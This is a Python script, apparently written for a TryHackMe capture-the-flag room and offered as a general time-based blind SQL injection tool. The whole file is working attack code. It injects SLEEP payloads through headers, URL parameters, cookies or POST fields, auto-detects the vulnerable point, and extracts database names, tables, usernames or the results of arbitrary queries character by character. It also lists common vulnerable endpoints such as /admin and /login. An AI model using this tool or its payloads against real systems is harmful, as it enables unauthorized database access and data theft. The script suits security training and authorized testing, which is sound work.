#!/usr/bin/env python3
"""
I made this for SQHell tryhackme room but it can be used as a general Time-Based SQL Injection Tool
"""

import requests
import time
import argparse
import string
from typing import List, Callable, Optional

class TimeBasedSQLi:
    def __init__(self, target_url: str, delay: int = 3, injection_point: str = "header"):
        self.target_url = target_url
        self.delay = delay
        self.session = requests.Session()
        self.injection_point = injection_point  # header, param, cookie, etc.
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
    def send_payload(self, payload: str) -> bool:
        """
        Send SQL injection payload to the target
        Returns True if delay occurred (condition true), False otherwise
        """
        start_time = time.time()
        
        try:
            if self.injection_point == "header":
                headers = {'X-Forwarded-For': payload}
                response = self.session.get(self.target_url, headers=headers, timeout=self.delay + 2)
            elif self.injection_point == "param":
                # For GET parameter injection
                response = self.session.get(self.target_url, params={'id': payload}, timeout=self.delay + 2)
            elif self.injection_point == "cookie":
                # For cookie injection
                cookies = {'session': payload}
                response = self.session.get(self.target_url, cookies=cookies, timeout=self.delay + 2)
            elif self.injection_point == "post":
                # For POST data injection
                data = {'username': payload, 'password': 'test'}
                response = self.session.post(self.target_url, data=data, timeout=self.delay + 2)
            else:
                raise ValueError(f"Unknown injection point: {self.injection_point}")
                
        except requests.exceptions.Timeout:
            return True
        except requests.exceptions.RequestException as e:
            print(f"[-] Request error: {e}")
            return False
        
        elapsed = time.time() - start_time
        return elapsed >= self.delay
    
    def test_condition(self, condition: str) -> bool:
        """
        Test a SQL condition using time-based injection
        """
        # Different payload templates for various SQL injection contexts
        payload_templates = {
            "header": "' OR ({condition}) AND SLEEP({delay})-- -",
            "param": "' OR ({condition}) AND SLEEP({delay})-- -", 
            "cookie": "' OR ({condition}) AND SLEEP({delay})-- -",
            "post": "' OR ({condition}) AND SLEEP({delay})-- -"
        }
        
        template = payload_templates.get(self.injection_point, "' OR ({condition}) AND SLEEP({delay})-- -")
        payload = template.format(condition=condition, delay=self.delay)
        
        return self.send_payload(payload)
    
    def extract_data(self, 
                   query_template: str,
                   charset: str = string.printable,
                   max_length: int = 100,
                   progress_callback: Optional[Callable] = None) -> str:
        """
        General method to extract data using time-based blind SQL injection
        """
        result = ""
        position = 1
        
        while len(result) < max_length:
            char_found = False
            
            for char in charset:
                # Escape single quotes for SQL
                if char == "'":
                    test_char = "''"
                else:
                    test_char = char
                
                condition = query_template.format(position=position, char=test_char)
                
                if self.test_condition(condition):
                    result += char
                    position += 1
                    char_found = True
                    
                    if progress_callback:
                        progress_callback(result)
                    else:
                        print(f"\r[+] Extracted: {result}", end="", flush=True)
                    break
            
            if not char_found:
                print(f"\n[!] No more characters at position {position}")
                break
        
        return result

def detect_vulnerability(url: str, injection_points: List[str]) -> Optional[str]:
    """
    Detect which injection point is vulnerable
    """
    test_condition = "1=1"
    
    for point in injection_points:
        print(f"[*] Testing {point} injection...")
        sqli = TimeBasedSQLi(url, injection_point=point)
        
        # Test if vulnerable
        if sqli.test_condition(test_condition):
            print(f"[+] Vulnerable to {point} injection!")
            return point
        
        time.sleep(1)  # Avoid overwhelming the server
    
    print("[-] No vulnerability detected")
    return None

def main():
    parser = argparse.ArgumentParser(
        description='General Time-Based SQL Injection Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Basic usage with auto-detection
  %(prog)s -u http://target.com/page
  
  # Specific injection point
  %(prog)s -u http://target.com/login --injection-point post
  
  # Extract database info
  %(prog)s -u http://target.com/page --extract version
  
  # Custom extraction
  %(prog)s -u http://target.com/page --query "SELECT table_name FROM information_schema.tables LIMIT 1"

Common vulnerable endpoints:
  /login, /search, /profile, /product, /user, /api, /admin, /debug
        '''
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target URL')
    parser.add_argument('-d', '--delay', type=int, default=3, help='Sleep delay in seconds')
    parser.add_argument('--injection-point', 
                       choices=['header', 'param', 'cookie', 'post', 'auto'],
                       default='auto',
                       help='Injection point to test')
    
    # Extraction options
    parser.add_argument('--extract', 
                       choices=['version', 'database', 'tables', 'users', 'flag'],
                       help='Pre-defined extraction types')
    parser.add_argument('--query', help='Custom SQL query to extract data')
    parser.add_argument('--table', help='Table name for data extraction')
    parser.add_argument('--column', help='Column name for data extraction')
    
    args = parser.parse_args()
    
    print(f"[*] Target: {args.url}")
    print(f"[*] Delay: {args.delay} seconds")
    print("-" * 50)
    
    try:
        # Auto-detect vulnerability if requested
        if args.injection_point == 'auto':
            injection_points = ['header', 'param', 'post', 'cookie']
            vulnerable_point = detect_vulnerability(args.url, injection_points)
            
            if not vulnerable_point:
                print("[-] No SQL injection vulnerability detected")
                return
                
            injection_point = vulnerable_point
        else:
            injection_point = args.injection_point
        
        sqli = TimeBasedSQLi(args.url, args.delay, injection_point)
        
        # Pre-defined extraction queries
        extraction_queries = {
            'version': "SUBSTRING(@@version,{position},1)='{char}'",
            'database': "SUBSTRING(database(),{position},1)='{char}'",
            'flag': "SUBSTRING((SELECT flag FROM flag LIMIT 1),{position},1)='{char}'",
            'users': "SUBSTRING((SELECT username FROM users LIMIT 1),{position},1)='{char}'",
            'tables': "SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1),{position},1)='{char}'"
        }
        
        if args.extract:
            if args.extract in extraction_queries:
                query_template = extraction_queries[args.extract]
                print(f"[*] Extracting {args.extract}...")
                result = sqli.extract_data(query_template=query_template)
                print(f"\n[+] {args.extract.capitalize()}: {result}")
            else:
                print(f"[-] Unknown extraction type: {args.extract}")
        
        elif args.query:
            # Custom query - wrap it properly for extraction
            wrapped_query = f"SUBSTRING(({args.query}),{{position}},1)='{{char}}'"
            print(f"[*] Executing custom query...")
            result = sqli.extract_data(query_template=wrapped_query)
            print(f"\n[+] Result: {result}")
        
        elif args.table and args.column:
            # Extract from specific table/column
            query_template = f"SUBSTRING((SELECT `{args.column}` FROM `{args.table}` LIMIT 1),{{position}},1)='{{char}}'"
            print(f"[*] Extracting from {args.table}.{args.column}...")
            result = sqli.extract_data(query_template=query_template)
            print(f"\n[+] Data: {result}")
        
        else:
            # Default: try to extract database name
            print("[*] No specific extraction requested, trying database name...")
            result = sqli.extract_data(query_template=extraction_queries['database'])
            print(f"\n[+] Database: {result}")
            
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
    except Exception as e:
        print(f"\n[ERROR] {e}")

if __name__ == "__main__":
    main()